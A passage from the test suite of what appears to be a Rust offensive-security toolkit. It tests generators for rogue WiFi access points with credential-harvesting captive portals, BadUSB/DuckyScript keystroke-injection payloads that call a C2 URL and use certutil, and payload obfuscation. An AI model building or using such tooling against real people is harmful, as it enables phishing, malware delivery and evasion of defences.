        let cfg = generate_pineapple_config("Test_AP");
        assert_eq!(cfg.channel, 6);
    }

    #[test]
    fn pineapple_variants() {
        let fw = PineappleVariant::free_wifi();
        assert_eq!(fw.ssid, "Free_WiFi");
        assert_eq!(fw.security, "none");

        let corp = PineappleVariant::corporate();
        assert_eq!(corp.ssid, "Corporate_Guest");
        assert_eq!(corp.security, "WPA2");

        let hotel = PineappleVariant::hotel();
        assert_eq!(hotel.ssid, "Hotel_Guest");

        let airport = PineappleVariant::airport();
        assert_eq!(airport.ssid, "Airport_Free_WiFi");
    }

    #[test]
    fn captive_portal_templates() {
        assert!(GENERIC_PORTAL_HTML.contains("form"));
        assert!(GENERIC_PORTAL_HTML.contains("Free_WiFi"));
        assert!(CORPORATE_PORTAL_HTML.contains("Employee ID"));
        assert!(HOTEL_PORTAL_HTML.contains("Room Number"));
        assert!(AIRPORT_PORTAL_HTML.contains("Terms of Service"));
    }

    #[test]
    fn hid_report_descriptor_not_empty() {
        assert!(!HID_REPORT_DESCRIPTOR.is_empty());
        assert!(HID_REPORT_DESCRIPTOR.len() > 50);
    }

    #[test]
    fn ducky_compiler_produces_reports() {
        let cmds = vec![
            DuckyCmd::Delay(100),
            DuckyCmd::String("hi".to_string()),
            DuckyCmd::Keys("ENTER".to_string()),
        ];
        let mut compiler = DuckyScriptCompiler::new();
        let reports = compiler.compile(&cmds);
        assert!(!reports.is_empty());
        assert!(compiler.report_count() > 0);
    }

    #[test]
    fn ducky_compiler_delay_marker() {
        let cmds = vec![DuckyCmd::Delay(500)];
        let mut compiler = DuckyScriptCompiler::new();
        let reports = compiler.compile(&cmds);
        // Delay produces a marker report [0xFF, 0xFF, hi, lo]
        assert_eq!(reports.len(), 4);
        assert_eq!(reports[0], 0xFF);
        assert_eq!(reports[1], 0xFF);
        assert_eq!(reports[2], 0x01); // 500 >> 8 = 1
        assert_eq!(reports[3], 0xF4); // 500 & 0xFF = 244
    }

    #[test]
    fn key_to_hid_mapping() {
        assert_eq!(key_to_hid("ENTER"), Some((0x28, 0x00)));
        assert_eq!(key_to_hid("ESC"), Some((0x29, 0x00)));
        assert_eq!(key_to_hid("CTRL"), Some((0x00, 0x01)));
        assert_eq!(key_to_hid("SHIFT"), Some((0x00, 0x02)));
        assert_eq!(key_to_hid("ALT"), Some((0x00, 0x04)));
        assert_eq!(key_to_hid("GUI"), Some((0x00, 0x08)));
        assert_eq!(key_to_hid("F1"), Some((0x3A, 0x00)));
        assert_eq!(key_to_hid("F12"), Some((0x45, 0x00)));
        assert_eq!(key_to_hid("UNKNOWN"), None);
    }

    #[test]
    fn char_to_hid_mapping() {
        assert_eq!(char_to_hid('a'), Some((0x04, 0x00)));
        assert_eq!(char_to_hid('A'), Some((0x04, 0x02)));
        assert_eq!(char_to_hid(' '), Some((0x2C, 0x00)));
        assert_eq!(char_to_hid('\n'), Some((0x28, 0x00)));
        assert_eq!(char_to_hid('z'), Some((0x1D, 0x00)));
        assert_eq!(char_to_hid('Z'), Some((0x1D, 0x02)));
    }

    #[test]
    fn xor_encode_decode() {
        let key = 0x42u8;
        let encoded = xor_encode("hello", key);
        let decoded = xor_encode(&encoded, key);
        assert_eq!(decoded, "hello");
    }

    #[test]
    fn rot13_encode_decode() {
        let encoded = rot13_encode("hello");
        assert_eq!(encoded, "uryyb");
        let decoded = rot13_encode(&encoded);
        assert_eq!(decoded, "hello");
    }

    #[test]
    fn base64_encode_roundtrip() {
        let input = b"test payload";
        let encoded = base64_encode(input);
        assert!(!encoded.is_empty());
        assert_eq!(base64_encode(&[]), "");
    }

    #[test]
    fn payload_obfuscation_apply() {
        let input = "test payload";
        assert_eq!(PayloadObfuscation::None.apply(input), input);
        assert_ne!(PayloadObfuscation::XOR { key: 0x42 }.apply(input), input);
        assert_ne!(PayloadObfuscation::Base64.apply(input), input);
        assert_ne!(PayloadObfuscation::Rot13.apply(input), input);
    }

    #[test]
    fn hardware_generate_ducky_kind() {
        let args = Value::Map(Default::default());
        let result = hardware_generate(&args);
        assert!(result.is_ok());
        let (out, extra) = result.unwrap();
        assert!(!out.is_empty());
        assert!(extra.iter().any(|(k, _)| *k == "kind"));
    }

    #[test]
    fn hardware_generate_badusb_kind() {
        let mut fields = BTreeMap::new();
        fields.insert("kind".to_string(), upk::s("badusb"));
        fields.insert("c2_url".to_string(), upk::s("http://c2/p"));
        fields.insert("payload".to_string(), upk::s("svchost"));
        let args = Value::Map(fields);
        let result = hardware_generate(&args);
        assert!(result.is_ok());
        let (out, _) = result.unwrap();
        assert!(out.contains("certutil"));
    }

    #[test]
    fn hardware_generate_pineapple_kind() {
        let mut fields = BTreeMap::new();
        fields.insert("kind".to_string(), upk::s("pineapple"));
        let args = Value::Map(fields);
        let result = hardware_generate(&args);
        assert!(result.is_ok());
        let (out, _) = result.unwrap();
        assert!(!out.is_empty());
        assert!(out.contains("<!DOCTYPE html>"));
    }

    #[test]
    fn hardware_generate_unknown_kind_errors() {
        let mut fields = BTreeMap::new();
        fields.insert("kind".to_string(), upk::s("unknown"));
        let args = Value::Map(fields);
        let result = hardware_generate(&args);
        assert!(result.is_err());
        assert!(result.unwrap_err().contains("unknown hardware kind"));
    }

    #[test]
    fn hardware_compile_task_returns_reports() {
        let mut fields = BTreeMap::new();
        fields.insert(
            "script".to_string(),
            upk::s("DELAY 100\nSTRING hi\nENTER\n"),
        );
        let args = Value::Map(fields);
        let result = hardware_compile_task(&args).unwrap();
        let (_, extra) = result;
        assert!(extra.iter().any(|(k, _)| *k == "report_bytes"));
        assert!(extra.iter().any(|(k, _)| *k == "hid_report_hex"));
    }

    #[test]
    fn hardware_obfuscate_task_returns_fields() {
        let mut fields = BTreeMap::new();
        fields.insert("script".to_string(), upk::s("DELAY 1000\nSTRING test\n"));
        fields.insert("method".to_string(), upk::s("xor"));
        let args = Value::Map(fields);
        let result = hardware_obfuscate_task(&args).unwrap();
        let (_, extra) = result;
        assert!(extra.iter().any(|(k, _)| *k == "method"));
        assert!(extra.iter().any(|(k, _)| *k == "length"));
    }

    #[test]
    fn hardware_ducky_obfuscation() {
        let mut fields = BTreeMap::new();
        fields.insert("c2_url".to_string(), upk::s("http://c2/p"));
        fields.insert("payload".to_string(), upk::s("beacon"));
        fields.insert("obfuscate".to_string(), upk::s("base64"));
        let args = Value::Map(fields);
        let result = hardware_ducky(&args).unwrap();
        let (_, extra) = result;
        assert!(extra.iter().any(|(k, _)| *k == "obfuscation"));
    }

    #[test]
    fn hardware_wifipineapple_variant_selection() {
        let mut fields = BTreeMap::new();
        fields.insert("ap_name".to_string(), upk::s("corporate"));
        let args = Value::Map(fields);
        let result = hardware_wifipineapple(&args).unwrap();
        let (out, _) = result;
        assert!(out.contains("Corporate_Guest"));
        assert!(out.contains("WPA2"));
    }

    #[test]
    fn hardware_wifipineapple_default_free_wifi() {
        let args = Value::Map(Default::default());
        let result = hardware_wifipineapple(&args).unwrap();
        let (out, _) = result;
        assert!(out.contains("Free_WiFi"));
    }
}
